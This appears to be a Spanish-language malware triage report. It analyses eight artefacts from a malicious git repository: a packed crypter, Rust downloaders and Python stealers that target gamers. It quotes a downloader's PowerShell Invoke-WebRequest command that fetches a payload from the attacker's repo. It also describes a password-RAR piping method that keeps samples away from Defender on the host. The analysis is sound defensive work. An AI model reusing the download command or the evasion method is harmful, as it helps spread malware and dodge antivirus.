# Triage de la primera ola: 8 artefactos sin analizar — 2026-12-22

## Contexto

Enumeración exhaustiva de `wlt56-history` (git rev-list --all --objects): **33 archivos
únicos** commiteados históricamente. De ellos, 25 figuraban ya en informes previos.
Los **8 restantes** nunca habían sido triados. Todos pertenecen a la primera ola
(dic-2024 – feb-2025), la fase embrionaria de la operación.

## Resultados del triage

| Archivo | Commit | Tamaño | Tecnología | Veredicto |
|---|---|---|---|---|
| `mims.exe` | 2024-12-30 | 2.202 KB | C nativo | **PACKED** — entropía 8.0 en todo el cuerpo, timestamp PE = 0 (antiforense), imports mínimos (kernel32 CreateProcessA + msvcrt). Crypter stub. Defender lo firma (bloqueo on-access en host). Requiere unpacking dinámico en VM. **Es el PRIMER artefacto del repo (día 0 de la cuenta)** |
| `bazuken.exe` | 2025-01-03 | 270 KB | Rust | Downloader stub → embebe `powershell -Command "Invoke-WebRequest -Uri '…/wlt56/raw/main/zuwax.exe'`". Gemelo de baguvix (mismo tamaño) |
| `baguvix.exe` | 2025-01-05 | 270 KB | Rust | Idéntico downloader → `zuwax.exe`. "baguvix" = cheat code de invencibilidad GTA San Andreas — coherente con victimología gamer |
| `x3imvjlb.exe` | 2025-01-09 | 13.9 MB | PyInstaller | **Prysmax Python stealer completo** tras reversing pasivo de 4 transformaciones (ver `X3IMVJLB-LOADER-ANALYSIS-20261222.md`). Entropía baja 0.18 (overlay PKG) |
| `Photos_2024.exe` | 2025-01-10 | 5.4 MB | Rust+reqwest | Downloader con nombre señuelo → `PAROHY.bat`. **Build user `XOSJOJKKSKS44`** — el mismo disposable user de la era WCA: el toolchain ya existía en enero 2025 |
| `zzzzz.exe` | 2025-01-12 | 9.4 MB | PyInstaller | Otro payload Python empaquetado |
| `buxs.exe` | 2025-01-14 | 5.4 MB | Rust | Downloader → `PAROHY1.bat`. Entropía 0.38 (padding masivo — probablemente icono/recursos inflados como FUD) |
| `max.bat` | 2025-02-04 | ? | bat | Blob no localizado en objects actuales (posible renombrado a max.lua o purga) |

## Lo que esto cambia de la narrativa

1. **La operación nació el 2024-12-30 con un crypter** (`mims.exe`, packed, ts=0),
   no con los droppers simples que se narraban como origen.
2. **El usuario de build `XOSJOJKKSKS44` aparece ya en enero 2025** en Photos_2024.exe —
   el toolchain Rust con reqwest + disposable users precede 8 meses a la era WCA.
3. Patrón de la primera ola confirmado: stubs Rust descargando bats del propio repo
   (`zuwax`, `PAROHY`, `PAROHY1`) — el repo era simultáneamente distribución Y staging.
4. Nombres de señuelo gamer (`baguvix` = cheat GTA) ya presentes desde el día 5 —
   la victimología es consistente desde el origen.

## Pendiente dentro de estos 8

- `mims.exe`: unpacking dinámico en la VM (Defender lo firma en host — es el único
  de los 8 con detección activa, lo cual sugiere que el payload empaquetado es conocido).
  Nota posterior: `mims.rar` ya está inventariado pasivamente como RAR5 — contiene
  `mims.bin` de 2.201.600 bytes con datos cifrados y cabeceras visibles; esto no
  sustituye el dinámico, solo completa la custodia/contenedor.
- `zzzzz.exe`: completar revisión del PYZ restante (x3imvjlb ya quedó resuelto pasivamente como Prysmax Python)
- `zuwax.exe`: mencionado en OSINT-ATTRIBUTION pero sin análisis propio (destino de los
  stubs bazuken/baguvix — sumar al pendiente)

## Metodología (reusable)

- Extracción de blobs sin checkout: `git cat-file blob <sha> > file`
- Evasión de purga Defender en host: `rar a -pinfected` + `rar p -inul -pinfected file.rar`
  piped a python — bytes jamás en disco host
- `mims.exe` es el único artefacto del historial que Defender firma activamente
